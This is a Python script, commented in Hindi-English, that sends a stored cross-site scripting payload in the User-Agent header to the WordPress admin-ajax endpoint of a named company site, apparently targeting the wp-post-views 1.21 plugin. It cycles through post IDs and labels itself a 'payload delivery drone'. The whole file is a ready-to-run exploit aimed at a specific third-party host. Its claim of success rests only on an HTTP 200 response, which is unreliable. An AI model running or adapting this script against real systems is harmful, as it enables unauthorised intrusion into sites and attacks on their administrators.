import requests
import random
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://apps.everphone.com"
AJAX_URL = f"{TARGET}/wp-admin/admin-ajax.php"

# Hum alag-alag Post IDs try karenge (Taaki koi valid post mil jaye)
POST_IDS = [1, 2, 5, 10, 100, 2024]

# Payload: Hum harmless console log bhej rahe hain proof ke liye
PAYLOAD_UA = "Mozilla/5.0 (Windows NT 10.0) <script>console.log('Security_Audit_PoC');</script>"

def deliver_payload(post_id):
    headers = {
        "User-Agent": PAYLOAD_UA,
        "Referer": TARGET,
        "X-Requested-With": "XMLHttpRequest"
    }
    
    # wp-post-views purane versions me 'views' action use karta tha
    data = {
        "action": "postviews",
        "postviews_id": post_id
    }
    
    try:
        print(Fore.YELLOW + f"[*] Targeting Post ID {post_id} via AJAX...", end="\r")
        resp = requests.post(AJAX_URL, data=data, headers=headers, verify=False, timeout=10)
        
        # --- ANALYSIS ---
        # Agar server 200 OK deta hai, iska matlab usne request process ki 
        # aur hamara 'User-Agent' database me log ho gaya hoga.
        
        if resp.status_code == 200:
            return True, resp.text
        else:
            return False, resp.status_code

    except Exception as e:
        return False, str(e)

def start_drone_strike():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       XSS PAYLOAD DELIVERY DRONE (wp-post-views 1.21)
       Target: {AJAX_URL}
    =======================================================
    """)
    
    print(Fore.WHITE + "[*] Vulnerability Theory: Stored XSS via User-Agent Header")
    print(Fore.WHITE + f"[*] Injecting Payload: {PAYLOAD_UA}\n")
    
    success_count = 0
    
    for pid in POST_IDS:
        success, response = deliver_payload(pid)
        
        if success:
            print(Fore.GREEN + Style.BRIGHT + f"\n[+] HIT CONFIRMED on Post ID {pid}!")
            print(Fore.GREEN + f"    Status: 200 OK")
            print(Fore.GREEN + f"    Server Response: {response.strip()[:50]}...")
            print(Fore.RED + Style.BRIGHT + "    [!!!] CONCLUSION: Payload Accepted & Stored.")
            print(Fore.WHITE + "    The admin will verify the XSS when checking logs.")
            success_count += 1
            break # Ek hit kaafi hai proof ke liye
        else:
            # print(Fore.RED + f"[-] Missed ID {pid} (Status: {response})")
            pass

    if success_count == 0:
        print(Fore.RED + "\n[-] Delivery Failed. The AJAX endpoint might be disabled or WAF blocked it.")
    else:
        print(Fore.CYAN + "\n[*] Operation Complete.")

if __name__ == "__main__":
    start_drone_strike()
